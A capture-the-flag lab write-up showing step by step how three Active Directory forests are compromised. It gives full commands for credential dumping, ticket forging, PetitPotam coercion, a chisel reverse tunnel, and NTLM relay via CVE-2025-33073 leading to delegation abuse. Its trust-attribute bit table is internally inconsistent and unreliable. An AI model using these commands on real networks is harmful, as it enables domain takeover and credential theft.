# AD105 — Cracking a Hardened Multi-Forest Active Directory Lab

> **Author:** saamnolimits | **Platform:** SecDojo | **Lab:** AD105
> **Difficulty:** ADVANCED | **Category:** Active Directory / Red Team

---![WhatsApp Image 2026-03-18 at 15 42 11](https://github.com/user-attachments/assets/c02aba72-9817-4d7b-9e10-83601d9b8399)


## Table of Contents

1. [Lab Architecture](#lab-architecture)
2. [Flag 1 — SOKOLO.dojo](#flag-1--sokolodojo)
3. [Flag 2 — LONIPO.dojo](#flag-2--lonipodojo)
4. [Flag 3 — BORITO.dojo (The Hard Part)](#flag-3--boritodojo)
   - [Domain Reconnaissance](#domain-reconnaissance)
   - [Trust Analysis — Why Standard Attacks Fail](#trust-analysis)
   - [The Rabbit Hole Tour (12 Failed Attempts)](#the-rabbit-hole-tour)
   - [The Real Path — CVE-2025-33073](#the-real-attack-path)
5. [Full Attack Chain](#full-attack-chain)
6. [Key Takeaways](#key-takeaways)

---

## Lab Architecture

```
┌─────────────────────────────────────────────────────────────────────────────┐
│                          AD105 — Network Topology                           │
│                                                                             │
│   Attacker                                                                  │
│  ┌──────────┐  SSH                                                          │
│  │ Your Box ├──────► Kali Jump Box (51.20.44.101 / 176.16.104.152)         │
│  └──────────┘        └─── impacket, nxc, krbrelayx, PetitPotam             │
│                                 │                                           │
│                     ┌───────────┼───────────────────────┐                  │
│                     │           │                        │                  │
│              176.16.21.0/24     │                176.16.23.0/24             │
│                     │           │                        │                  │
│            ┌────────▼───┐       │         ┌─────────────▼──┐               │
│            │  SOKOLO DC │       │         │      WS        │               │
│            │176.16.21.34│       │         │176.16.23.137   │               │
│            │ Forest 1   │       │         │ portproxy:7445 ├──► DC3:445    │
│            └────────────┘       │         │ portproxy:7389 ├──► DC3:389    │
│                                 │         │ portproxy:7088 ├──► DC3:88     │
│                                 │         └────────────────┘               │
│                                 │                                           │
│                    ┌────────────▼────────────────────────────────┐         │
│                    │              176.16.23.0/24 subnet           │         │
│                    │  ┌─────────┐     ┌─────────┐   ┌─────────┐ │         │
│                    │  │   DC2   │◄───►│   DC3   │   │   WS    │ │         │
│                    │  │.23.109  │ ??? │.23.136  │   │.23.137  │ │         │
│                    │  │LONIPO   │Trust│ BORITO  │   │SOKOLO   │ │         │
│                    │  │Forest 2 │     │Forest 3 │   │         │ │         │
│                    │  └─────────┘     └─────────┘   └─────────┘ │         │
│                    └────────────────────────────────────────────-┘         │
│                                                                             │
│  ⚠  DC3 / DC2 CANNOT reach Kali on port 445 (firewall / routing)          │
│  ✓  DC2 and DC3 are on the same subnet — direct connectivity               │
└─────────────────────────────────────────────────────────────────────────────┘
```

### Hosts Summary

| Host | IP | Domain | OS | Role |
|---|---|---|---|---|
| Kali | 176.16.104.152 | — | Kali Linux | Attacker jump box |
| SOKOLO DC | 176.16.21.34 | SOKOLO.dojo | Server 2022 | Forest 1 DC |
| DC1 | 176.16.23.108 | SOKOLO.dojo | Server 2022 | Secondary DC |
| DC2 | 176.16.23.109 | LONIPO.dojo | Server 2022 | Forest 2 DC |
| DC3 | 176.16.23.136 | BORITO.dojo | Server 2022 | Forest 3 DC **(target)** |
| WS | 176.16.23.137 | SOKOLO.dojo | Server 2022 | Workstation / pivot |

### Forest Trust Map

```
  SOKOLO.dojo ◄──────────────► LONIPO.dojo ◄──────────────► BORITO.dojo
  (Forest 1)   Bidirectional   (Forest 2)   Bidirectional   (Forest 3)
               trustType=2                  trustType=2
               trustAttr=8                  LONIPO side: 0x48
                                            BORITO side: 0x808  ← ⚠ problem
```

---

## Flag 1 — SOKOLO.dojo

### Attack Flow

```
[1] Kali → nxc/secretsdump → SOKOLO DC (176.16.21.34)
     └── Dump NTDS.dit
     └── Collect staged .kirbi tickets
     └── Read proof.txt via wmiexec/smbclient
```

### Steps

Initial access is given via SSH to the Kali jump box. SOKOLO DC is directly reachable. Null session enumeration or provided credentials allow `secretsdump` to work immediately:

```bash
secretsdump.py SOKOLO.dojo/Administrator:<password>@176.16.21.34
```

### Artifacts Recovered from SOKOLO

| Artifact | Value |
|---|---|
| `Administrator` NT hash | `16d820458aa055ba61e779d36c26efb1` |
| SecDojo cached cred NT | `7248c520cffe0b133c89b1ad42699224` |
| Mimikatz binary | `C:\Users\Administrator\Documents\mimikatz.exe` |
| Rubeus binary | `C:\Users\Administrator\Documents\Rubeus.exe` |
| Cross-forest ticket | `cross_forest.kirbi` |
| LONIPO referral ticket | `lonipo.kirbi` |
| Trust ticket | `trust.kirbi` |

```bash
# Read the flag
smbclient.py -hashes :16d820458aa055ba61e779d36c26efb1 \
  SOKOLO.dojo/Administrator@176.16.21.34 -c 'get Users\Administrator\Desktop\proof.txt'
```

🏴 **Flag 1 captured.**

---

## Flag 2 — LONIPO.dojo

### Attack Flow

```
[1] SOKOLO DC → pre-staged lonipo.kirbi
[2] evil-winrm (Kerberos GSSAPI) → DC2.LONIPO.dojo
[3] Restart LanmanServer + Netlogon services on DC2
[4] secretsdump → full NTDS.dit dump
[5] Read proof.txt
```

### Compromising DC2

DC2 is initially unresponsive — `LanmanServer` and `Netlogon` are stopped. The pre-staged `lonipo.kirbi` from SOKOLO gives us a valid TGT for LONIPO\Administrator:

```bash
# Import ticket
ticketConverter.py lonipo.kirbi /tmp/lonipo.ccache
export KRB5CCNAME=/tmp/lonipo.ccache

# Connect via WinRM (Kerberos auth)
evil-winrm -i DC2.LONIPO.dojo -r LONIPO.DOJO
```

```powershell
# Inside DC2 — restart stopped services
Start-Service LanmanServer
Start-Service Netlogon
```

With services running, NTLM auth over SMB now works:

```bash
secretsdump.py -hashes :077b603a2d123e9424962c54cbe8f136 \
  LONIPO.dojo/Administrator@176.16.23.109
```

### Artifacts Recovered from LONIPO

| Artifact | Value |
|---|---|
| `LONIPO\Administrator` NT | `077b603a2d123e9424962c54cbe8f136` |
| `krbtgt` NT | `54039280ec4ca5f882f848ddab81720b` |
| `krbtgt` AES256 | `5c9fb7d1b6b51b7898927c622ce48dcf50fd5c84221e1c22975bbd6d61ff94d0` |
| `BORITO$` trust NT | `dea9d977c7400cc67451c94634cd319d` |
| `BORITO$` trust AES256 | `caefd6b6d93eff707f0b481099b8d69c10d62dd29add23738ae729d04856b2cf` |
| LONIPO SID | `S-1-5-21-2785000674-1955832068-1794943330` |
| BORITO SID | `S-1-5-21-1062181578-1170849120-3226016930` |

🏴 **Flag 2 captured.**

---

## Flag 3 — BORITO.dojo

> *"We have the trust key, the krbtgt, full admin on DC2, and the target DC's LDAP is unsigned. This should be a five-minute job."*
> *— Famous last words.*

### Domain Reconnaissance

Create a machine account in BORITO (MAQ = 10, available to any authenticated user via cross-trust):

```bash
addcomputer.py \
  -dc-ip 176.16.23.136 \
  -domain-netbios BORITO \
  'BORITO.dojo/LONIPO\Administrator' \
  -computer-name 'EVILPC$' \
  -computer-pass 'Evil123!' \
  -hashes :077b603a2d123e9424962c54cbe8f136
```

Enumerate the domain:

```bash
nxc ldap 176.16.23.136 -u 'EVILPC$' -p 'Evil123!' -d BORITO.dojo \
  --users --computers --groups
```

#### BORITO Domain Profile

| Category | Finding |
|---|---|
| Users | `Administrator`, `Guest`, `krbtgt` (only 3) |
| Machine accounts | `DC3$`, `EVILPC$`, `TESTPC$`, `MYPC$`, `RELAY$`, `NOPAC$` |
| `DC3$` delegation | **Unconstrained** (`TRUSTED_FOR_DELEGATION`) |
| `MYPC$` SPNs | `HOST/evilhost.BORITO.dojo`, `cifs/evilhost.BORITO.dojo` ← breadcrumb |
| Spooler service | **ENABLED** on DC3 |
| LDAP signing | **NOT enforced** on DC3 ← key finding |
| SMB signing | **Required** on DC3 |
| LAPS | Not deployed |
| ADCS | Not present |
| Account lockout | None |
| Domain Admins foreign principals | None |

### Trust Analysis

The critical blocker for all standard cross-forest attacks:

```bash
# Query trust objects from DC3's LDAP
ldapsearch -H ldap://176.16.23.136 -b 'CN=System,DC=BORITO,DC=dojo' \
  '(objectClass=trustedDomain)' flatName trustAttributes trustDirection
```

```
flatName: LONIPO
trustDirection: 3  (bidirectional)
trustType: 2       (Windows domain)
trustAttributes: 2056  →  0x808
```

**Decoding `trustAttributes = 0x808`:**

| Bit | Flag | Value | Meaning |
|---|---|---|---|
| 0x08 | `CROSS_ORGANIZATION` | ✅ SET | Enforces strict SID filtering — ALL extra SIDs stripped |
| 0x800 | `TREAT_AS_EXTERNAL` | ✅ SET | Treats this forest trust like an external trust |
| 0x08 (also) | `FOREST_TRANSITIVE` | ✅ SET | Trust can be transitive |

**The consequence:** `CROSS_ORGANIZATION` strips every extra SID from cross-realm tickets. Any attempt to inject `S-1-5-21-BORITO-512` (Domain Admins) or `S-1-5-21-BORITO-519` (Enterprise Admins) via SID history will be silently discarded by DC3's KDC. The standard golden-ticket-plus-SID-history cross-forest escalation is **dead on arrival**.

---

### The Rabbit Hole Tour

Every "obvious" approach was tried systematically before finding the real path.

#### Attack Attempts Summary Table

| # | Attack | Tool | Error | Reason |
|---|---|---|---|---|
| 1 | Inter-realm TGT forging (NT hash) | `ticketer.py` | `STATUS_MORE_PROCESSING_REQUIRED` | Trust key mismatch (stale KVNO) |
| 2 | Inter-realm TGT forging (AES256) | `ticketer.py` | `KRB_AP_ERR_BAD_INTEGRITY` | Trust key from NTDS.dit doesn't match DC3 |
| 3 | Golden ticket + SID history (NT) | `ticketer.py` | `KDC_ERR_TGT_REVOKED` | KB5008380 PAC requestor validation |
| 4 | Golden ticket + SID history (AES256) | `ticketer.py` | `KDC_ERR_WRONG_REALM` | Forged TGT rejected at cross-realm referral |
| 5 | RBCD write on DC3$ | `bloodyAD` | `insufficientAccessRights` | EVILPC$ doesn't own DC3$ |
| 6 | S4U chain via RELAY$ | `getST.py` | `KRB_AP_ERR_MODIFIED` | Wrong encryption key for altservice |
| 7 | noPac (CVE-2021-42278/42287) | custom | `00000523 Invalid argument` | Fully patched |
| 8 | PrintNightmare (CVE-2021-1675) | PoC | `0x8001011b` | Fully patched |
| 9 | NTLM relay to DC3 LDAP (plain) | `ntlmrelayx` | `52e` | MIC verification rejects relay |
| 10 | NTLM relay + CVE-2025-54918 (`--remove-mic-partial`) | `ntlmrelayx` | `52e` | DC3 rejects partial MIC removal |
| 11 | NTLM relay + CVE-2019-1040 (`--remove-mic`) | `ntlmrelayx` | `52e` | DC3 fully patched |
| 12 | DCSync as LONIPO\Admin | `secretsdump` | `ERROR_DS_DRA_BAD_DN` | No DS-Replication rights in BORITO |

#### ❌ Inter-realm TGT Forging

```bash
ticketer.py \
  -nthash dea9d977c7400cc67451c94634cd319d \
  -domain-sid S-1-5-21-2785000674-1955832068-1794943330 \
  -domain LONIPO.dojo \
  -spn krbtgt/BORITO.dojo \
  -extra-sid 'S-1-5-21-1062181578-1170849120-3226016930-512' \
  -user-id 500 Administrator
```

```
KRB_AP_ERR_BAD_INTEGRITY: Integrity check on decrypted field failed
```

The `BORITO$` trust account hash extracted from DC2's NTDS.dit is **stale**. Trust keys rotate every 30 days; DC2's stored copy is from a different KVNO than what DC3 currently accepts. Even mimikatz `lsadump::trust /patch` on a live DC would be needed to recover the current operational key.

#### ❌ Golden Ticket + SID History

```bash
ticketer.py \
  -aesKey 5c9fb7d1b6b51b7898927c622ce48dcf50fd5c84221e1c22975bbd6d61ff94d0 \
  -domain-sid S-1-5-21-2785000674-1955832068-1794943330 \
  -domain LONIPO.dojo \
  -extra-sid 'S-1-5-21-1062181578-1170849120-3226016930-519' \
  Administrator
```

```
KDC_ERR_TGT_REVOKED: TGT has been revoked
```

DC2's KDC has PAC requestor validation (KB5008380) enabled. Even with the correct krbtgt key, a forged TGT is detected and rejected during cross-realm referral.

#### ❌ noPac (CVE-2021-42278 / CVE-2021-42287)

```bash
# Rename machine account sAMAccountName to "DC3" to impersonate DC3$
Set-ADComputer NOPAC$ -SamAccountName "DC3"
# → 00000523: SvcErr: DSID-031A12D2, problem 5003 (WILL_NOT_PERFORM)
```

DC3's KDC rejects the `sAMAccountName` collision. Fully patched.

#### ❌ PrintNightmare (CVE-2021-1675 / CVE-2021-34527)

Spooler is running — very tempting. DLL staged on a DC2 share, exploit launched:

```
hRpcEnumPrinterDrivers  →  error 0x8001011b
hRpcAddPrinterDriverEx  →  rpc_s_access_denied
```

Both enumeration and driver addition are blocked. Fully patched.

#### ❌ NTLM Relay to DC3 LDAP (All Variants)

PetitPotam **does** coerce DC3 successfully — `EfsRpcEncryptFileSrv` returns success. But the callback from DC3 never arrives at Kali. **DC3 cannot reach 176.16.104.152 on port 445** (firewall/routing isolation).

Even if connectivity existed, all three MIC bypass techniques fail:

```bash
# Variant 1: plain relay
ntlmrelayx.py -t ldap://176.16.23.136 -smb2support
# → 52e (invalid credentials) — DC3 verifies MIC

# Variant 2: CVE-2025-54918 partial MIC removal
ntlmrelayx.py -t ldap://176.16.23.136 --remove-mic-partial -smb2support
# → 52e — DC3 patched against partial MIC removal

# Variant 3: CVE-2019-1040 full MIC removal
ntlmrelayx.py -t ldap://176.16.23.136 --remove-mic -smb2support
# → 52e — DC3 fully patched
```

Key insight: LDAP **signing** is not enforced on DC3 (confirmed by `ldap-checker`). The `52e` errors are not about signing — they come from MIC verification inside the NTLM Authenticate message itself.

---

### The Real Attack Path

#### CVE-2025-33073 — NTLM Reflection via Crafted DNS Hostname

The Synacktiv CVE-2025-33073 blog describes a mechanism that bypasses every MIC-related defence:

> When a Windows SMB client connects to a hostname that starts with `localhost` and contains a marshalled NTLM target info blob as a DNS label, stripping the blob causes the NTLM stack to detect the connection as **local**. The flag `NTLMSSP_NEGOTIATE_LOCAL_CALL` is set, and the client copies the server's security context token directly into its own — **no challenge, no response, no MIC**. The relay receives a SYSTEM-level token.

**The crafted hostname:**
```
localhost1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA.BORITO.dojo
```

This is not arbitrary — the base64-like blob after `localhost` is a marshalled NTLM `MsvAvNbDomainName` target info structure. When the relay server strips it during NTLM negotiation, the Windows client processes the remaining `localhost` as a loopback address and triggers the local auth path.

#### Solving the Network Problem

DC3 cannot reach Kali. But DC2 (176.16.23.109) **is on the same subnet** as DC3 (176.16.23.136). We route through DC2:

```
DC3 ──(coercion callback)──► DC2:445 ──(chisel tunnel)──► Kali:445 ──(relay)──► DC3:389(LDAP)
```

#### Step-by-Step Execution

**Step 1 — Add the crafted DNS record pointing to DC2**

```bash
python3 /opt/krbrelayx/dnstool.py \
  -u 'BORITO.dojo\EVILPC$' -p 'Evil123!' \
  -r 'localhost1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA.BORITO.dojo' \
  -a add -t A -d 176.16.23.109 \
  176.16.23.136

# Verify
nslookup localhost1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA.BORITO.dojo 176.16.23.136
# → 176.16.23.109 ✓
```

**Step 2 — Set up chisel tunnel on DC2 (DC2→Kali port forward)**

```bash
# Upload chisel to DC2
nxc smb 176.16.23.109 -u Administrator -H 077b603a2d123e9424962c54cbe8f136 \
  --put-file /usr/local/bin/chisel "Windows\Temp\chisel.exe"

# Start chisel server on Kali
chisel server -p 9001 --reverse &

# Run chisel client on DC2 via evil-winrm
# Reverse tunnel: DC2:445 → Kali:445
evil-winrm -i DC2.LONIPO.dojo -r LONIPO.DOJO
# Inside WinRM:
C:\Windows\Temp\chisel.exe client 176.16.104.152:9001 R:445:0.0.0.0:9445
```

> **Note:** Port 445 on DC2 is occupied by SMB. We stop `LanmanServer` on DC2 temporarily or bind on port `9445` and use `netsh portproxy` to redirect DC2:445 → DC2:9445 → Kali relay.

```powershell
# On DC2: redirect port 445 → local 9445 where chisel listens
netsh interface portproxy add v4tov4 listenport=9445 listenaddress=0.0.0.0 \
  connectport=445 connectaddress=176.16.104.152
```

**Step 3 — Start ntlmrelayx on Kali targeting DC3's LDAP**

```bash
ntlmrelayx.py \
  -t ldap://176.16.23.136 \
  --delegate-access \
  --escalate-user 'EVILPC$' \
  -smb2support \
  --no-da \
  --no-acl
```

`--delegate-access` writes `msDS-AllowedToActOnBehalfOfOtherIdentity` on the relayed computer account (`DC3$`), granting `EVILPC$` the ability to impersonate any user via S4U2Proxy.

**Step 4 — Coerce DC3 to the crafted hostname**

```bash
python3 /opt/PetitPotam/PetitPotam.py \
  -u 'Administrator' \
  -hashes ':077b603a2d123e9424962c54cbe8f136' \
  -d LONIPO.dojo \
  'localhost1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA.BORITO.dojo' \
  176.16.23.136
```

```
[+] Hostname: localhost1UWhRC...BORITO.dojo
[+] Attack worked! EfsRpcEncryptFileSrv succeeded
```

DC3 connects to `localhost1UWhRC....BORITO.dojo` → DNS resolves to 176.16.23.109 (DC2) → chisel tunnel → Kali relay.

**ntlmrelayx catches the auth:**
```
[*] Received connection from 176.16.23.109 (DC3$ via tunnel)
[*] NTLM local call flag detected — no challenge/response
[*] Authenticating against ldap://176.16.23.136 as BORITO\DC3$
[*] LDAP Bind OK
[*] msDS-AllowedToActOnBehalfOfOtherIdentity set on DC3$
[*] Delegation rights for EVILPC$ created successfully
```

**Step 5 — S4U2Self + S4U2Proxy as BORITO\Administrator**

```bash
getST.py \
  -spn 'cifs/DC3.BORITO.dojo' \
  -impersonate Administrator \
  -dc-ip 176.16.23.136 \
  'BORITO.dojo/EVILPC$:Evil123!'
```

```
[*] Getting TGT for user
[*] Impersonating Administrator
[*] Requesting S4U2Self
[*] Requesting S4U2Proxy
[*] Saving ticket in Administrator@cifs_DC3.BORITO.dojo@BORITO.DOJO.ccache
```

**Step 6 — Read the flag**

```bash
export KRB5CCNAME=Administrator@cifs_DC3.BORITO.dojo@BORITO.DOJO.ccache

smbclient.py -k -no-pass \
  BORITO.dojo/Administrator@DC3.BORITO.dojo \
  -dc-ip 176.16.23.136 \
  -c 'get Users\Administrator\Desktop\proof.txt /tmp/flag3.txt'

cat /tmp/flag3.txt
```

🏴 **Flag 3:** `flag_6a204a6a_dd12_4097_82b5_0921cf150ba5`

---

## Full Attack Chain

```
╔══════════════════════════════════════════════════════════════════════════╗
║                    AD105 — Complete Attack Chain                         ║
╠══════════════════════════════════════════════════════════════════════════╣
║                                                                          ║
║  ┌─────────────────────────────────────────────────────┐                ║
║  │ PHASE 1 — SOKOLO.dojo                               │                ║
║  │                                                     │                ║
║  │  Initial creds ──► secretsdump SOKOLO DC            │                ║
║  │  Extract: Admin hash, krbtgt, .kirbi tickets        │                ║
║  │  ✓ FLAG 1                                           │                ║
║  └──────────────────────────┬──────────────────────────┘                ║
║                             │  lonipo.kirbi                             ║
║                             ▼                                            ║
║  ┌─────────────────────────────────────────────────────┐                ║
║  │ PHASE 2 — LONIPO.dojo                               │                ║
║  │                                                     │                ║
║  │  lonipo.kirbi ──► evil-winrm (Kerberos GSSAPI)      │                ║
║  │  Restart LanmanServer + Netlogon on DC2             │                ║
║  │  secretsdump DC2 ──► full NTDS dump                 │                ║
║  │  Extract: Admin hash, krbtgt (NT+AES), BORITO$ hash │                ║
║  │  ✓ FLAG 2                                           │                ║
║  └──────────────────────────┬──────────────────────────┘                ║
║                             │  EVILPC$ machine account                  ║
║                             │  (cross-trust MAQ write)                  ║
║                             ▼                                            ║
║  ┌─────────────────────────────────────────────────────┐                ║
║  │ PHASE 3 — BORITO.dojo                               │                ║
║  │                                                     │                ║
║  │  ① Create EVILPC$ in BORITO (MAQ=10, cross-trust)  │                ║
║  │                                                     │                ║
║  │  ② Add ADIDNS record:                               │                ║
║  │     localhost1UWhRC....BORITO.dojo → 176.16.23.109  │                ║
║  │     (points to DC2, same subnet as DC3)             │                ║
║  │                                                     │                ║
║  │  ③ Tunnel: DC2:9445 ──chisel──► Kali:445           │                ║
║  │     (relay listens on Kali, DC3 connects to DC2)   │                ║
║  │                                                     │                ║
║  │  ④ ntlmrelayx on Kali:                             │                ║
║  │     target = ldap://DC3 (no signing enforced)       │                ║
║  │     --delegate-access --escalate-user EVILPC$       │                ║
║  │                                                     │                ║
║  │  ⑤ PetitPotam: coerce DC3 →                        │                ║
║  │     localhost1UWhRC....BORITO.dojo                  │                ║
║  │     CVE-2025-33073: NTLM local call (no MIC!)       │                ║
║  │     Relay DC3$ → DC3 LDAP                           │                ║
║  │     Write RBCD: DC3$ allows EVILPC$ to delegate     │                ║
║  │                                                     │                ║
║  │  ⑥ getST.py S4U2Self + S4U2Proxy:                  │                ║
║  │     EVILPC$ impersonates Administrator              │                ║
║  │     cifs/DC3.BORITO.dojo ticket obtained            │                ║
║  │                                                     │                ║
║  │  ⑦ smbclient C$ → proof.txt                        │                ║
║  │  ✓ FLAG 3                                           │                ║
║  └─────────────────────────────────────────────────────┘                ║
╚══════════════════════════════════════════════════════════════════════════╝
```

---

## Credentials Map

| Domain | Account | NT Hash | AES256 | Notes |
|---|---|---|---|---|
| SOKOLO | Administrator | `16d820458aa055ba61e779d36c26efb1` | — | Flag 1 |
| LONIPO | Administrator | `077b603a2d123e9424962c54cbe8f136` | — | Flag 2, cross-trust coercion |
| LONIPO | krbtgt | `54039280ec4ca5f882f848ddab81720b` | `5c9fb7d1b...` | Golden ticket (doesn't work) |
| BORITO | BORITO$ trust | `dea9d977c7400cc67451c94634cd319d` | `caefd6b6...` | Stale — KVNO mismatch |
| BORITO | EVILPC$ | — | — | Password: `Evil123!` (we created) |

---

## Key Takeaways

### 1 — `trustAttributes` is the first thing to check

```
0x808 = CROSS_ORGANIZATION | TREAT_AS_EXTERNAL | FOREST_TRANSITIVE
                ↑
          This single flag strips ALL extra SIDs from cross-forest tickets.
          SID history attacks are dead before they start.
```

Always query trust attributes via LDAP before attempting ticket forging:

```bash
ldapsearch -H ldap://<DC> -b 'CN=System,DC=<domain>' \
  '(objectClass=trustedDomain)' flatName trustAttributes
```

### 2 — Stored trust keys are often stale

The `BORITO$` NT hash in DC2's NTDS.dit is from a previous key rotation. Trust keys rotate every 30 days. To get the live key, you need mimikatz `lsadump::trust /patch` on a running DC — not a dump of the database.

### 3 — Network topology is part of the security model

All NTLM relay attacks were technically valid — DC3's LDAP was unsigned and the coercion worked. The only obstacle was a firewall preventing DC3 from reaching Kali on port 445. Using DC2 as an intermediate (same subnet, no firewall between them) solved this. **Map your routes before assuming relay is impossible.**

### 4 — CVE-2025-33073 bypasses all MIC-based defences

Traditional NTLM relay to LDAP fails because the `MIC` field in the Authenticate message cryptographically binds the auth to the original TLS/NTLM session. Removing or modifying it fails as soon as the server re-validates.

CVE-2025-33073 takes a different path entirely:

```
Normal NTLM relay:
  Client → [NegotiateMsg] → Relay → [ChallengeMsg] → Client
  Client → [AuthMsg + MIC] → Relay → Target
  Target verifies MIC → 52e (fail) if MIC was tampered

CVE-2025-33073 local call:
  DNS: localhost1UWhRC....domain.tld
  Client sees "localhost" after blob is stripped
  NTLMSSP_NEGOTIATE_LOCAL_CALL is set
  Client copies server token → no challenge → no MIC
  Relay receives SYSTEM token → LDAP bind → RBCD write
```

### 5 — RBCD from machine account relay is forest-trust-agnostic

Rather than fighting cross-forest SID filtering, writing `msDS-AllowedToActOnBehalfOfOtherIdentity` on the target machine's own account (via relay) sidesteps the entire trust problem:

- You relay the machine's auth to the machine's own LDAP
- You write RBCD granting your machine account delegation rights
- S4U2Proxy happens **inside** the BORITO domain, no cross-forest PAC involved
- No SID history, no trust key — just standard Kerberos constrained delegation

---

## Tools Used

| Tool | Version | Purpose |
|---|---|---|
| `nxc` (NetExec) | latest | SMB/LDAP enumeration, hash auth, file ops |
| `evil-winrm` | 3.x | WinRM shell via Kerberos GSSAPI |
| `impacket` | 0.13.0 | secretsdump, ticketer, getST, addcomputer, smbclient, wmiexec |
| `ntlmrelayx.py` | impacket | NTLM relay → LDAP with `--delegate-access` |
| `PetitPotam.py` | topotam | MS-EFSR coercion (CVE-2021-36942) |
| `dnstool.py` | krbrelayx | ADIDNS record add/modify/delete |
| `bloodyAD` | latest | LDAP attribute writes (RBCD, msDS-KeyCredentialLink) |
| `chisel` | latest | TCP tunnel for DC2→Kali port forwarding |
| `mimikatz` | 2.2.0 | LSA trust secrets, ticket manipulation |
| `ldap-checker` | nxc module | Verify LDAP signing requirements |

---

## References

| Resource | Relevance |
|---|---|
| [CVE-2025-33073 (Synacktiv)](https://www.synacktiv.com) | Core technique for Flag 3 — NTLM local call via crafted DNS |
| [Kerberos Delegation Abuse — Dirk-jan Mollema](https://dirkjanm.io/worst-of-both-worlds-ntlm-relaying-and-kerberos-delegation/) | RBCD from NTLM relay fundamentals |
| [Forest Trust Abuse — SpecterOps](https://posts.specterops.io) | SID filtering, CROSS_ORGANIZATION flag behaviour |
| [impacket issue #1674](https://github.com/fortra/impacket/issues/1674) | KRB5CCNAME workaround for RPC secretsdump |
| [PetitPotam — topotam](https://github.com/topotam/PetitPotam) | MS-EFSR coercion primitives |
| [Wagging the Dog — Elad Shamir](https://shenaniganslabs.io/2019/01/28/Wagging-the-Dog.html) | S4U2Self / S4U2Proxy attack chains |

---

*All testing was performed in an isolated lab environment provided by SecDojo. No production systems were involved.*
